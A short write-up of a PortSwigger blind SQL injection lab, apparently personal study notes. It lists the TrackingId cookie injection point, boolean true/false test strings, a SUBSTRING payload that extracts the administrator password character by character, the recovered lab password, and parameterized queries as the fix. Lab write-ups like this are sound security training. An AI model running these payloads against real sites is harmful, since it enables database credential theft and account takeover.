# PortSwigger Blind SQLi Lab — Conditional Responses

- **Lab:** Blind SQL injection with conditional responses
- **Injection point:** `TrackingId` cookie
- **Boolean oracle:**
  - `' AND '1'='1` → "Welcome back!" (TRUE)
  - `' AND '1'='2` → no message (FALSE)
- **User confirmed:** `administrator` exists
- **Password length:** 20 characters
- **Extraction payload:** `' AND (SELECT SUBSTRING(password,pos,1) FROM users WHERE username='administrator')='c`
- **Automation:** Python `requests` script checked each position against a-z, 0-9
- **Extracted password:** `kgbzvov9d9eifchefkz2`
- **Fix:** Parameterized queries / prepared statements
